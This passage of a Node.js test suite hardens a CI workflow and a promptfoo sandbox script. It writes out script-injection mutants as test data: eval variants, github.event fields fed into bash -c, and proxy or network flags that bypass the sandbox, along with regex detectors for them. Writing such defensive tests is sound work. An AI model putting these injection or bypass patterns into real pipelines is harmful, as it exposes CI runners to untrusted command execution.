        FAKE_MODE: mode,
        FAKE_LOG: path.join(tmp, 'fake.log'),
        FAKE_HOME: `${root}/home`,
        FAKE_CONFIG_DIR: `${root}/pf-config`,
        PIDDIR: path.join(tmp, 'pids'),
        TEST_PARENT_PID: String(process.pid),
        NODE_OPTIONS: `--require "${path.join(tmp, 'preload.cjs')}"`,
      },
    });
    fs.closeSync(errFd);
    const read = (f) => (fs.existsSync(f) ? fs.readFileSync(f, 'utf8') : '');
    return { status: r.status, signal: r.signal, stderr: read(path.join(tmp, 'stderr.txt')), denyLog: read(path.join(tmp, 'out', 'deny.log')), fakeLog: read(path.join(tmp, 'fake.log')) };
  } finally {
    // Stop every node process this run started that is still alive (a failing script leaves the deny proxy; a timeout leaves children).
    // A PID is signalled only while its command line still names this run's temp dir (PID reuse).
    const pidDir = path.join(tmp, 'pids');
    if (fs.existsSync(pidDir)) {
      for (const f of fs.readdirSync(pidDir)) {
        if (processCommand(f).includes(tmp)) {
          try { process.kill(Number(f), 'SIGTERM'); } catch { /* already gone */ }
        }
      }
    }
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}
/** [mode of the fake promptfoo, what the script must say when it fails]. */
const SANDBOX_BAD_MODES = [
  ['smoke_failures', /smoke stats/],
  ['smoke_errors', /smoke stats/],
  ['smoke_short', /smoke stats/],
  ['empty_rc0', /empty fixture exited 0/],
  ['empty_rc1', /empty fixture exited 1/],
  ['empty_errors', /unexpected stats/],
  ['empty_successes', /unexpected stats/],
  ['request', /deny proxy exited 1/],
];
/** Runs the script against the fake promptfoo: the good run must pass and every misbehaving run (or only those named in `only`) must fail. */
function sandboxBehaviorProblems(sh, only = null) {
  const out = [];
  let ok;
  try { ok = runSandbox(sh, 'ok'); } catch (e) { return [`sandbox behaviour run impossible: ${e.message}`]; }
  if (ok.status !== 0) out.push(`sandbox run with a well-behaved promptfoo exited ${ok.status}${ok.signal ? ` (${ok.signal})` : ''}: ${ok.stderr.trim().split('\n').slice(-2).join(' | ')}`);
  else {
    const calls = ok.fakeLog.trim().split('\n').map((l) => JSON.parse(l).cfg).join(',');
    if (calls !== 'promptfooconfig.yaml,promptfoo-empty-fixture.yaml') out.push(`sandbox run called promptfoo with: ${calls}`);
    if (!/"event":"stopped","denied":0/.test(ok.denyLog)) out.push('sandbox run did not stop the deny proxy cleanly with zero denied requests');
  }
  for (const [mode, re] of SANDBOX_BAD_MODES.filter(([m]) => only === null || only.includes(m))) {
    const r = runSandbox(sh, mode);
    if (r.status === 0) out.push(`sandbox run exits 0 although promptfoo misbehaves (${mode})`);
    else if (!re.test(r.stderr)) out.push(`sandbox run (${mode}) failed for another reason (status ${r.status}): ${r.stderr.trim().split('\n').slice(-2).join(' | ')}`);
  }
  return out;
}
const sandboxProblems = (sh) => [...sandboxStructureProblems(sh), ...sandboxBehaviorProblems(sh)];

/** Gate 5 latency assertion step, run for real: valid telemetry exits 0, every invalid shape exits non-zero. */
function latencyStepProblems(run) {
  const out = [];
  const cases = [
    ['valid', JSON.stringify({ sidecar: { latencies_ms: [1.5, 2] } }), true],
    ['no sidecar', '{}', false],
    ['empty list', JSON.stringify({ sidecar: { latencies_ms: [] } }), false],
    ['negative', JSON.stringify({ sidecar: { latencies_ms: [-1] } }), false],
    ['string', JSON.stringify({ sidecar: { latencies_ms: ['x'] } }), false],
    ['null', JSON.stringify({ sidecar: { latencies_ms: [null] } }), false],
    ['not JSON', 'nope', false],
    ['missing file', null, false],
  ];
  for (const [label, body, expectOk] of cases) {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-latency-'));
    try {
      fs.mkdirSync(path.join(tmp, 'parity'));
      if (body !== null) fs.writeFileSync(path.join(tmp, 'parity', 'parity-output.txt'), body);
      const r = spawnSync('bash', ['-eo', 'pipefail', '-c', run], { cwd: tmp, encoding: 'utf8', env: { ...process.env, RUNNER_TEMP: tmp } });
      if (expectOk && r.status !== 0) out.push(`valid telemetry makes the step exit ${r.status}: ${r.stderr.trim()}`);
      if (!expectOk && r.status === 0) out.push(`telemetry "${label}" exits 0 (the latency assertion is neutered)`);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  }
  return out;
}

/** Gate 3 unicode: the divergence check is the whole step, nothing before, after or around it. */
function checkUnicode(jobsObj) {
  const step = stepNamed(jobsObj.unicode, /^Fail on any Node\/Python divergence/);
  assert.deepEqual(scriptLogical(step.run), ['PYTHON="$(command -v python)" node ts/scripts/unicode-divergence.mjs --check'], 'unicode --check step must be exactly that one command');
  for (const k of ['if', 'continue-on-error', 'env', 'shell']) assert.ok(!(k in step), `unicode --check step must not have ${k}`);
}

// Any `${{ }}` that mentions github.event / github.head_ref / github.base_ref in dot or bracket form, in any function
// (toJSON, format, ...), any case (expressions are case-insensitive).
const UNTRUSTED_RE = /\$\{\{[\s\S]*?\bgithub\s*(?:\.\s*(?:event|head_ref|base_ref)\b|\[\s*['"](?:event|head_ref|base_ref)['"]\s*\])[\s\S]*?\}\}/i;
/** Untrusted event data in any run script, env value or `with:` value (step, job, workflow) - script injection even without eval. */
const BARE_GITHUB_RE = /\$\{\{(?:(?!\}\})[\s\S])*?\bgithub\b(?!\s*\.)(?:(?!\}\})[\s\S])*?\}\}/i;
function untrustedProblems(doc) {
  const out = [];
  const scan = (v, where) => { if (typeof v === 'string' && BARE_GITHUB_RE.test(v)) out.push(`bare github context (toJSON(github) holds the event) in ${where}: ${v.slice(0, 60)}`); if (typeof v === 'string' && UNTRUSTED_RE.test(v)) out.push(`github.event / head_ref expression in ${where}: ${v.slice(0, 60)}`); };
  for (const v of Object.values(doc.env ?? {})) scan(v, 'workflow env');
  for (const [jn, job] of Object.entries(doc.jobs)) {
    for (const v of Object.values(job.env ?? {})) scan(v, `${jn} env`);
    for (const step of stepsOf(job)) {
      scan(step.run, `${jn} run`);
      for (const v of Object.values(step.env ?? {})) scan(v, `${jn} step env`);
      for (const v of Object.values(step.with ?? {})) scan(v, `${jn} step with`);
    }
  }
  return out;
}
/** The one `exit 0` allowed: the healthz wait loop of the parity job's "Start the sidecar" step. */
const SIDECAR_WAIT_EXIT0 = 'curl -fsS -m 2 "$INGUARD_SIDECAR_URL/healthz" 2>/dev/null | grep "\\"model_sha256\\":\\"$INGUARD_MODEL_SHA256\\"" >/dev/null && exit 0';
/** Every `exit` must carry a non-zero integer literal; `exit 0`, bare `exit`, `exit $((0))`, `exit "$x"` end a step early with success. */
function earlyExitProblems(doc) {
  const out = [];
  for (const [jn, job] of Object.entries(doc.jobs)) {
    for (const step of stepsOf(job)) {
      if (typeof step.run !== 'string') continue;
      const waitStep = jn === 'parity' && /^Start the sidecar/.test(step.name ?? '');
      for (const t of scriptLogical(step.run)) {
        if (waitStep && t === SIDECAR_WAIT_EXIT0) continue;
        for (const cmd of simpleCommands(t)) {
          const w = commandWords(cmd);
          if (w[0] === 'exit' && !(w[1] !== undefined && /^[1-9]\d*$/.test(w[1]))) out.push(`${jn}: exit without a non-zero integer literal status ends a step early with success: ${t.split('\n')[0]}`);
        }
      }
    }
  }
  return out;
}
const INVISIBLE_RE = /[\r\u00a0\u1680\u180e\u2000-\u200f\u2028-\u202f\u205f-\u2064\u3000\ufeff]/;
/** A raw CR, NBSP or other space / format character in a run script hides from a trimmed line comparison. */
function invisibleProblems(doc) {
  const out = [];
  for (const [jn, job] of Object.entries(doc.jobs)) {
    for (const step of stepsOf(job)) if (typeof step.run === 'string' && INVISIBLE_RE.test(step.run)) out.push(`${jn}: raw CR / NBSP / invisible character in a run script`);
  }
  return out;
}

const ADVISORY_STEP = 'Base-image digest freshness (advisory; refresh ARG PYTHON_IMAGE deliberately)';
/** Ways to switch a step or job off without touching its `run:`: `if:` (only step-level `always()`), continue-on-error, timeout-minutes 0. */
function switchOffProblems(doc) {
  const out = [];
  const badTimeout = (v) => v !== undefined && !(typeof v === 'number' && v > 0);
  for (const [jn, job] of Object.entries(doc.jobs)) {
    if ('if' in job) out.push(`${jn}: job-level if: switches the whole job off`);
    if ('continue-on-error' in job) out.push(`${jn}: job-level continue-on-error`);
    if (badTimeout(job['timeout-minutes'])) out.push(`${jn}: job timeout-minutes must be a positive number`);
    for (const step of stepsOf(job)) {
      const label = `${jn}: ${step.name ?? step.uses ?? step.run?.split('\n')[0]}`;
      if ('if' in step && String(step.if) !== 'always()') out.push(`${label}: step if: other than exactly always() can switch the step off`);
      if ('continue-on-error' in step && !(jn === 'container' && step.name === ADVISORY_STEP && step['continue-on-error'] === true)) out.push(`${label}: continue-on-error is allowed only on the advisory base-image digest step of job container`);
      if (badTimeout(step['timeout-minutes'])) out.push(`${label}: step timeout-minutes must be a positive number`);
    }
  }
  const n = Object.values(doc.jobs).flatMap((j) => stepsOf(j)).filter((st) => 'continue-on-error' in st).length;
  if (n > 1) out.push(`exactly one continue-on-error is allowed in the whole workflow, found ${n}`);
  return out;
}

const WORKFLOW_ENV_ALLOWED = ['CI', 'NPM_CONFIG_FUND', 'NPM_CONFIG_UPDATE_NOTIFIER', 'PIP_DISABLE_PIP_VERSION_CHECK'];
const JOB_ENV_ALLOWED = { 'offline-eval': ['NODE_IMAGE'] };
/**
 * checkov 3.4.7 validates a workflow against its bundled GHA JSON schema and silently drops it (INFO log only, exit 0) when it
 * fails. The schema (checkov/github_actions/schemas.py) holds `oneOf [boolean, string, expressionSyntax]` for
 * `concurrency.cancel-in-progress`: an expression there matches twice and invalidates the workflow. That is the only key
 * that can dual-match a `oneOf` (tools/oneof_scan.py of the review; the other boolean/expression keys have no string branch).
 * Why not "continue-on-error is fine": checkov's YAML loader turns `true` into the string 'true', and every job already fails
 * the `normalJob` schema (its `runs-on` runner list is 2022-era), so `ci.yml` is accepted only through the loose
 * `reusableWorkflowCallJob` branch of the `jobs.*` `anyOf`; the pin on `cancel-in-progress` is what keeps that acceptance.
 * A checkov version bump must re-run the schema check (review tools/gha_schema_all.py against the new schemas.py); the gate 9
 * `jq` proof (both check types reported) is the backstop that fails CI if a bump or an edit makes checkov drop a file.
 */
function checkovSchemaProblems(doc) {
  const out = [];
  const walk = (node, trail) => {
    if (Array.isArray(node)) node.forEach((v, i) => walk(v, [...trail, i]));
    else if (node && typeof node === 'object') {
      for (const [k, v] of Object.entries(node)) {
        if (k === 'cancel-in-progress' && typeof v !== 'boolean') out.push(`${[...trail, k].join('.')}: must be a literal boolean (an expression makes checkov drop the workflow silently)`);
        walk(v, [...trail, k]);
      }
    }
  };
  walk(doc, []);
  return out;
}

const FORBIDDEN_NAME_RE = /^(?:RUNNER_|GITHUB_)|^(?:HOME|PATH|BASH_ENV|ENV|DOCKER_CONFIG)$/;
const FORBIDDEN_ASSIGN_RE = /(?:^|[\s;&|({`])(?:(?:export|declare|readonly|local|typeset)\s+(?:-\w+\s+)*)?(?:RUNNER_[A-Z_]*|GITHUB_[A-Z_]*|HOME|PATH|BASH_ENV|ENV|DOCKER_CONFIG)\+?=/;
const GITHUB_FILE_LINES = new Set([
  'echo "INGUARD_PYTHON=$GITHUB_WORKSPACE/.venv/bin/python" >> "$GITHUB_ENV"',
  `PYTHONPATH=python/tests/synthetic .venv/bin/python - "$RUNNER_TEMP/sidecar-model" "$GITHUB_ENV" <<'PYEOF'`,
]);
/** Environment of a gate is not changed by another step: no assignments to RUNNER_ or GITHUB_ names, HOME, PATH, BASH_ENV, ENV or DOCKER_CONFIG (env or script); GITHUB_ENV / GITHUB_PATH writes only from two pinned lines. */
function environmentProblems(doc) {
  const out = [];
  const checkEnv = (env, where) => { for (const k of Object.keys(env ?? {})) if (FORBIDDEN_NAME_RE.test(k)) out.push(`${where}: env ${k} is not allowed`); };
  checkEnv(doc.env, 'workflow');
  // exact allowlist: a workflow-level variable reaches every step, including both scanners (CKV_SKIP_CHECK, TRIVY_SKIP_DIRS, XDG_CACHE_HOME, ...)
  const wfEnv = Object.keys(doc.env ?? {}).sort();
  if (JSON.stringify(wfEnv) !== JSON.stringify(WORKFLOW_ENV_ALLOWED)) out.push(`workflow env must be exactly [${WORKFLOW_ENV_ALLOWED.join(', ')}], found [${wfEnv.join(', ')}]`);
  for (const [jn, job] of Object.entries(doc.jobs)) {
    const jobEnv = Object.keys(job.env ?? {}).sort();
    const want = JOB_ENV_ALLOWED[jn] ?? [];
    if (JSON.stringify(jobEnv) !== JSON.stringify(want)) out.push(`${jn}: job env must be exactly [${want.join(', ')}], found [${jobEnv.join(', ')}]`);
  }
  out.push(...checkovSchemaProblems(doc));
  for (const [jn, job] of Object.entries(doc.jobs)) {
    checkEnv(job.env, jn);
    for (const step of stepsOf(job)) {
      checkEnv(step.env, `${jn} step`);
      for (const v of [step.run, ...Object.values(step.env ?? {}), ...Object.values(job.env ?? {})]) if (typeof v === 'string' && /GITHUB_EVENT_PATH/.test(v)) out.push(`${jn}: GITHUB_EVENT_PATH (untrusted event payload)`);
      if (typeof step.run !== 'string') continue;
      for (const t of scriptLogical(step.run)) {
        const head = t.split('\n')[0];
        if (FORBIDDEN_ASSIGN_RE.test(t)) out.push(`${jn}: assignment to a RUNNER_ / GITHUB_ name, HOME, PATH, BASH_ENV, ENV or DOCKER_CONFIG: ${head}`);
        if (/\bGITHUB_(?:ENV|PATH|OUTPUT|STATE)\b/.test(t) && !GITHUB_FILE_LINES.has(t)) out.push(`${jn}: write to GITHUB_ENV / GITHUB_PATH / GITHUB_OUTPUT outside the two pinned lines: ${head}`);
      }
    }
  }
  return out;
}

/** The committed executable surface (ts/test/ci-surface.json): any ci.yml edit of an executable part fails, naming the first differing path. */
const SURFACE_FIXTURE = JSON.parse(fs.readFileSync(path.join(REPO, 'ts', 'test', 'ci-surface.json'), 'utf8'));
function surfaceProblems(yamlText) {
  const d = firstDiff(JSON.parse(JSON.stringify(ciSurface(YAML.parse(yamlText)))), SURFACE_FIXTURE);
  const show = (v) => (typeof v === 'string' ? JSON.stringify(v.slice(0, 160)) : JSON.stringify(v)?.slice(0, 160));
  return d === null ? [] : [`ci.yml surface differs from ts/test/ci-surface.json at ${d.path.replace(/^\$\.?/, '')}: got ${show(d.got)}, fixture ${show(d.want)} (an intended edit needs \`node ts/test/_regen-ci-surface.mjs\` in the same diff)`];
}

/** `.github/workflows` holds exactly ci.yml (a second workflow runs with its own steps) and `.github` holds only the workflows directory. */
function workflowDirProblems(workflowFiles, githubEntries) {
  const out = [];
  if (JSON.stringify([...workflowFiles].sort()) !== JSON.stringify(['ci.yml'])) out.push(`.github/workflows must hold exactly [ci.yml], found [${[...workflowFiles].sort().join(', ')}]`);
  if (JSON.stringify([...githubEntries].sort()) !== JSON.stringify(['workflows'])) out.push(`.github must hold only the workflows directory, found [${[...githubEntries].sort().join(', ')}]`);
  return out;
}

// Background processes: a runner orphan outlives its step and can rewrite files a later step reads (a Trivy config, the saved image tar,
// an installed tool). The rule is lexical: a bare `&`, `coproc`, `disown`, process substitution and a detached container are rejected here, and nohup, setsid, systemd-run, at and batch by the command-wrapper rule. An interpreter can still spawn a detached child (node, python), so gates 8, 9 and 11 are pinned step by step; the only legitimate `&` is the gate 5 sidecar start.
const GATE5_BG_LINE = '.venv/bin/python -m inguard.sidecar --host 127.0.0.1 --port "$INGUARD_SIDECAR_PORT" > "$RUNNER_TEMP/sidecar.log" 2>&1 &';
/** The line without single-quoted and ANSI-C-quoted bodies and backslash-escaped characters; double-quoted text stays (conservative: a literal `&` there is flagged too). */
function unquotedShell(line) {
  let out = '';
  let q = null;
  for (let k = 0; k < line.length; k += 1) {
    const c = line[k];
    if (q === 's') { if (c === "'") q = null; continue; }
    if (c === '\\') { k += 1; continue; }
    if (q === 'a') { if (c === "'") q = null; continue; }
    if (q === 'd') { if (c === '"') q = null; out += c; continue; }
    if (c === "'") q = 's';
    else if (c === '$' && line[k + 1] === "'") { q = 'a'; k += 1; }
    else if (c === '"') { q = 'd'; out += c; }
    else out += c;
  }
  return out;
}
function backgroundProblems(doc) {
  const out = [];
  for (const [jn, job] of Object.entries(doc.jobs)) for (const st of stepsOf(job)) {
    if (typeof st.run !== 'string') continue;
    for (const line of scriptLogical(st.run)) {
      if (jn === 'parity' && line === GATE5_BG_LINE) continue;
      const u = unquotedShell(stripComment(line));
      if (/(?<![&>|<])&(?![&>])/.test(u)) out.push(`${jn}: background job control (a bare &) outside the pinned gate 5 sidecar start: ${line.split('\n')[0]}`);
      if (/(?:^|[\s;&|(){])(?:coproc|disown)(?=[\s;&|(){]|$)/.test(u)) out.push(`${jn}: coproc / disown (a process that outlives the step): ${line.split('\n')[0]}`);
      if (/[<>]\(/.test(u)) out.push(`${jn}: process substitution <( ) / >( ) (an asynchronous process that outlives the command): ${line.split('\n')[0]}`);
      if (/\bdocker\s+(?:(?:container\s+)?start\b|compose\s+up\b|(?:container\s+)?run\b[^;&|]*\s(?:-[A-Za-z]*d[A-Za-z]*|--detach)(?=[\s=]|$))/.test(u)) out.push(`${jn}: a detached container (docker run -d / --detach, docker start, docker compose up) outlives the step: ${line.split('\n')[0]}`);
    }
  }
  return out;
}

/** Every structural rule of this suite for a workflow text; behaviour of eval/pf-sandbox.sh is checked separately. */
function gateProblems(yamlText, sh = SANDBOX_SH) {
  const out = ciProblems(yamlText);
  const doc = YAML.parse(yamlText);
  out.push(...untrustedProblems(doc), ...earlyExitProblems(doc), ...invisibleProblems(doc), ...switchOffProblems(doc), ...environmentProblems(doc), ...backgroundProblems(doc));
  for (const [name, f] of [['gate 3 unicode', () => checkUnicode(doc.jobs)], ['gate 5', () => checkGate5(doc.jobs)], ['gate 7', () => checkGate7(doc.jobs, sh)]]) {
    try { f(); } catch (e) { out.push(`${name}: ${e.message}`); }
  }
  return out;
}

test('Task 002-26: the real workflow and the gate 7 script file pass every rule; the script runs against a fake promptfoo', () => {
  assert.deepEqual(gateProblems(text), []);
  assert.deepEqual(workflowDirProblems(fs.readdirSync(path.join(REPO, '.github', 'workflows')), fs.readdirSync(path.join(REPO, '.github'))), []);
  assert.deepEqual(surfaceProblems(text), [], 'ci.yml surface pin (run `node ts/test/_regen-ci-surface.mjs` after an intended edit)');
  assert.deepEqual(sandboxProblems(SANDBOX_SH), []);
  assert.ok(!text.includes('PF_SCRIPT') && !/\beval\s+"/.test(text.replace(/--prefix eval\b/g, '')), 'no eval step and no PF_SCRIPT remain in ci.yml');
  const syntax = spawnSync('bash', ['-n', SANDBOX_PATH], { encoding: 'utf8' });
  assert.equal(syntax.status, 0, syntax.stderr);
});

test('TC-UNIT-02 (AC-11.1): `eval "$X"` inserted into any run step of any job fails the no-eval rule; so does it in the script file', () => {
  let n = 0;
  for (const [jn, job] of Object.entries(jobs)) {
    stepsOf(job).forEach((step, i) => {
      if (typeof step.run !== 'string') return;
      for (const form of ['eval "$X"', "'eval' \"$X\"", 'command eval "$X"', 'e=eval; $e "$X"', 'true && eval $X', 'if true; then eval "$X"; fi', 'x=$(eval "$X")']) {
        const doc = YAML.parse(text);
        doc.jobs[jn].steps[i].run = `${step.run.trimEnd()}\n${form}\n`;
        assert.match(ciProblems(YAML.stringify(doc)).join('\n'), /eval|command word contains an expansion|shell word/, `${jn} step ${i}: ${form}`);
        n += 1;
      }
    });
  }
  assert.ok(n > 100, `expected many insertions, got ${n}`);
  for (const form of ['eval "$X"', 'command eval "$X"', "'ev''al' $X", 'e=eval; "$e" "$X"']) {
    const mutated = mutate(SANDBOX_SH, 'set -euo pipefail\n', `set -euo pipefail\n${form}\n`);
    assert.match(sandboxStructureProblems(mutated).join('\n'), /eval/, form);
  }
});

test('Task 002-26 mutants of Q-9 (in memory, ci.yml): each fails the suite for its intended reason', () => {
  const LAT = `          node -e "\n          const t = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8'));\n          const l = t.sidecar`;
  const LAT_TAIL = '          " "$RUNNER_TEMP/parity/parity-output.txt"\n';
  const UNI = '        run: PYTHON="$(command -v python)" node ts/scripts/unicode-divergence.mjs --check\n';
  const UNI_LINE = 'PYTHON="$(command -v python)" node ts/scripts/unicode-divergence.mjs --check';
  const uni = (body) => mutate(text, UNI, `        run: |\n${body.map((x) => `          ${x}\n`).join('')}`);
  const wrapLat = (pre, post) => mutate(mutate(text, LAT, `${pre}${LAT}`), LAT_TAIL, `${LAT_TAIL}${post}`);
  const DOCKER_END = '            "$NODE_IMAGE" bash /work/eval/pf-sandbox.sh\n';
  const NO_STEP_EVAL = 'eval "$X"';
  const VERIFY = `        run: node -e "require('./dist/cjs/fence').verifyAssetPins(); console.log('asset pins ok')"\n`;
  const stepRun = (body) => mutate(text, VERIFY, `        run: |\n${body.split('\n').map((l) => `          ${l}\n`).join('')}          node -e "require('./dist/cjs/fence').verifyAssetPins(); console.log('asset pins ok')"\n`);
  const editJob = (jn, f) => {
    const doc = YAML.parse(text);
    f(doc.jobs[jn]);
    return YAML.stringify(doc);
  };
  const editStep = (jn, f) => editJob(jn, (j) => f(j.steps.find((x) => typeof x.run === 'string')));
  const firstRunStep = (jn, prefix) => {
    const doc = YAML.parse(text);
    const step = doc.jobs[jn].steps.find((x) => typeof x.run === 'string');
    step.run = `${prefix}${step.run}`;
    return YAML.stringify(doc);
  };
  const mutants = [
    // Q-9 #1: the sidecar-latency assertion of gate 5 neutered
    ['Q9-1 false && before the latency assertion', mutate(text, LAT, `          false && ${LAT.trimStart()}`), /latency assertion/],
    ['Q9-1 || true after the latency assertion', mutate(text, LAT_TAIL, '          " "$RUNNER_TEMP/parity/parity-output.txt" || true\n'), /latency assertion/],
    ['Q9-1 exit 0 before the latency assertion', mutate(text, LAT, `          exit 0\n${LAT}`), /latency assertion/],
    ['Q9-1 if false around it', wrapLat('          if false; then\n', '          fi\n'), /latency assertion/],
    ['Q9-1 never-called function around it', wrapLat('          unused() {\n', '          }\n'), /latency assertion/],
    ['Q9-1 exec true before it', mutate(text, LAT, `          exec true\n${LAT}`), /latency assertion/],
    ['Q9-1 heredoc swallows it', wrapLat("          : <<'EOT'\n", '          EOT\n'), /latency assertion/],
    ['Q9-1 continuation joins it to a comment-free no-op', mutate(text, LAT, `          : \\\n${LAT}`), /latency assertion/],
    ['Q9-1 $\'...\' quote hides it', mutate(text, LAT, `          : $'\\'\n${LAT}`), /latency assertion|quote/],
    ['Q9-1 || :', mutate(text, LAT_TAIL, '          " "$RUNNER_TEMP/parity/parity-output.txt" || :\n'), /latency assertion/],
    // Q-9 #2: exit 0 before the unicode --check (and the same family around it)
    ['Q9-2 exit 0 before the unicode check', uni(['exit 0', UNI_LINE]), /unicode --check step/],
    ['Q9-2 bare exit', uni(['exit', UNI_LINE]), /unicode --check step|exit 0/],
    ['Q9-2 false && check', uni([`false && ${UNI_LINE}`]), /unicode --check step/],
    ['Q9-2 check || true', uni([`${UNI_LINE} || true`]), /unicode --check step/],
    ['Q9-2 if false around the check', uni(['if false; then', UNI_LINE, 'fi']), /unicode --check step/],
    ['Q9-2 function around the check', uni(['f() {', UNI_LINE, '}']), /unicode --check step/],
    ['Q9-2 heredoc swallows the check', uni(["cat <<'EOT'", UNI_LINE, 'EOT']), /unicode --check step/],
    ['Q9-2 exec true before the check', uni(['exec true', UNI_LINE]), /unicode --check step/],
    ['Q9-2 check only in a comment', uni([`# ${UNI_LINE}`, 'true']), /unicode --check step/],
    ['Q9-2 continuation', uni([`true \\`, UNI_LINE]), /unicode --check step/],
    ['Q9-2 exit 0 in a step with if', mutate(text, '      - name: Fail on any Node/Python divergence not in assets/unicode/divergent-codepoints.json\n', '      - name: Fail on any Node/Python divergence not in assets/unicode/divergent-codepoints.json\n        if: always()\n'), /unicode --check step must not have if/],
    // Q-9 #5: github.event.* through a step env into eval
    ['Q9-5 github.event via env into eval', mutate(text, '      - name: Isolated install smoke (npm pack tarball + git+file:// checkout, ESM + CJS)\n        run: bash scripts/smoke-install-ts.sh\n', `      - name: Isolated install smoke (npm pack tarball + git+file:// checkout, ESM + CJS)\n        env:\n          TITLE: \${{ github.event.pull_request.title }}\n        run: |\n          ${NO_STEP_EVAL}\n          bash scripts/smoke-install-ts.sh\n`), /eval/],
    ['Q9-5 github.event via env (no eval)', mutate(text, '        run: bash scripts/smoke-install-ts.sh\n', '        env:\n          TITLE: ${{ github.event.pull_request.title }}\n        run: bash scripts/smoke-install-ts.sh\n'), /github\.event/],
    ['Q9-5 github.head_ref via job env', mutate(text, '      NODE_IMAGE: node:24', '      REF: ${{ github.head_ref }}\n      NODE_IMAGE: node:24'), /github\.event \/ head_ref/],
    ['Q9-5 github.event via env then bash -c', mutate(text, '        run: bash scripts/smoke-install-ts.sh\n', '        env:\n          T: ${{ github.event.head_commit.message }}\n        run: bash -c "$T"\n'), /hides commands|github\.event/],
    ['Q9-5 github.event via env then variable command', mutate(text, '        run: bash scripts/smoke-install-ts.sh\n', '        env:\n          T: ${{ github.event.head_commit.message }}\n        run: $T\n'), /command word taken from a variable|github\.event/],
    ['Q9-5 workflow env github.event', mutate(text, "  CI: 'true'\n", "  CI: 'true'\n  T: ${{ github.event.head_commit.message }}\n"), /github\.event/],
    // gate 7: the script came back into the workflow / the docker call weakened
    ['G7 PF_SCRIPT env + eval back', mutate(mutate(text, '        run: |\n          OUT="$RUNNER_TEMP/pf-out"', '        env:\n          PF_SCRIPT: echo hi\n        run: |\n          OUT="$RUNNER_TEMP/pf-out"'), DOCKER_END, `            "$NODE_IMAGE" bash -c 'eval "$PF_SCRIPT"'\n`), /eval|PF_SCRIPT/],
    ['G7 sh -c instead of the file', mutate(text, DOCKER_END, `            "$NODE_IMAGE" sh -c 'sh /work/eval/pf-sandbox.sh'\n`), /hides commands|docker command must end/],
    ['G7 other script path', mutate(text, DOCKER_END, '            "$NODE_IMAGE" bash /work/eval/other.sh\n'), /whole line|docker command must end/],
    ['G7 docker run || true', mutate(text, DOCKER_END, '            "$NODE_IMAGE" bash /work/eval/pf-sandbox.sh || true\n'), /whole line|docker command must end/],
    ['G7 false && docker run', mutate(text, '          docker run --rm --network=none', '          false && docker run --rm --network=none'), /docker|whole line/],
    ['G7 --network=host', mutate(text, '--network=none --read-only', '--network=host --read-only'), /whole line|docker/],
    ['G7 exit 0 before the docker run', mutate(text, '          OUT="$RUNNER_TEMP/pf-out"\n', '          exit 0\n          OUT="$RUNNER_TEMP/pf-out"\n'), /exit 0|exactly three/],
    ['G7 script mounted writable', mutate(text, '-v "$GITHUB_WORKSPACE:/work:ro"', '-v "$GITHUB_WORKSPACE:/work"'), /whole line/],
    // ---- round 1 review (B-1): the latency step may not be conditional on anything that differs between CI and a temp dir
    ['B1 [ -f ] || node -e', mutate(text, LAT, `          [ -f package.json ] || node -e "\n          const t = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8'));\n          const l = t.sidecar`), /latency assertion step must be exactly/],
    ['B1 test -s pid || node -e', mutate(text, LAT, `          test -s "$RUNNER_TEMP/sidecar.pid" || node -e "\n          const t = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8'));\n          const l = t.sidecar`), /latency assertion step must be exactly/],
    ['B1 if [ -d .git ]; then :; else', mutate(mutate(text, LAT, `          if [ -d .git ]; then :; else\n${LAT}`), LAT_TAIL, `${LAT_TAIL}          fi\n`), /latency assertion step must be exactly/],
    ['B1 [ ! -f ] || exit $((0))', mutate(text, LAT, `          [ ! -f package.json ] || exit $((0))\n${LAT}`), /latency assertion step must be exactly|exit without a non-zero/],
    ['B1 test ! -s || exit "$((0))"', mutate(text, LAT, `          test ! -s "$RUNNER_TEMP/sidecar.pid" || exit "$((0))"\n${LAT}`), /latency assertion step must be exactly|exit without a non-zero/],
    ['B1 step if: always()', mutate(text, '      - name: Assert per-window sidecar latency telemetry was published\n', '      - name: Assert per-window sidecar latency telemetry was published\n        if: always()\n'), /latency assertion step must not have if/],
    ['B1 step continue-on-error', mutate(text, '      - name: Assert per-window sidecar latency telemetry was published\n', '      - name: Assert per-window sidecar latency telemetry was published\n        continue-on-error: true\n'), /latency assertion step must not have continue-on-error/],
    // ---- B-2: extra middle flags of the docker call
    ['B2 -e NO_PROXY=*', mutate(text, '            -e NODE_USE_ENV_PROXY=1 \\\n', "            -e NODE_USE_ENV_PROXY=1 \\\n            -e NO_PROXY='*' \\\n"), /whole docker command must equal the pinned one/],
    ['B2 -e no_proxy=*', mutate(text, '            -e NODE_USE_ENV_PROXY=1 \\\n', "            -e NODE_USE_ENV_PROXY=1 \\\n            -e no_proxy='*' \\\n"), /whole docker command must equal the pinned one/],
    ['B2 -e NODE_USE_ENV_PROXY=0', mutate(text, '            -e NODE_USE_ENV_PROXY=1 \\\n', '            -e NODE_USE_ENV_PROXY=1 \\\n            -e NODE_USE_ENV_PROXY=0 \\\n'), /whole docker command must equal the pinned one/],
    ['B2 -v other.sh over the script', mutate(text, '            -w /work \\\n', '            -v "$GITHUB_WORKSPACE/eval/other.sh:/work/eval/pf-sandbox.sh:ro" \\\n            -w /work \\\n'), /whole docker command must equal the pinned one/],
    // ---- B-3: eval / shell / untrusted-context families
    ['B3 toJSON(github.event) env + $\'ev\\x61l\'', mutate(text, '        run: node -e "require(\'./dist/cjs/fence\').verifyAssetPins(); console.log(\'asset pins ok\')"\n', `        env:\n          T: \${{ toJSON(github.event.pull_request.title) }}\n        run: |\n          $'ev\\x61l' "$T"\n          node -e "require('./dist/cjs/fence').verifyAssetPins(); console.log('asset pins ok')"\n`), /ANSI-C string|github\.event/],
    ['B3 toJSON(github.event) env only', mutate(text, '      - name: verifyAssetPins (TS, built package)\n', "      - name: verifyAssetPins (TS, built package)\n        env:\n          T: ${{ toJSON(github.event.pull_request.title) }}\n"), /github\.event/],
    ['B3 format() of head_ref', mutate(text, '        run: npm test\n', "        env:\n          T: ${{ format('{0}', github.head_ref) }}\n        run: npm test\n"), /github\.event \/ head_ref/],
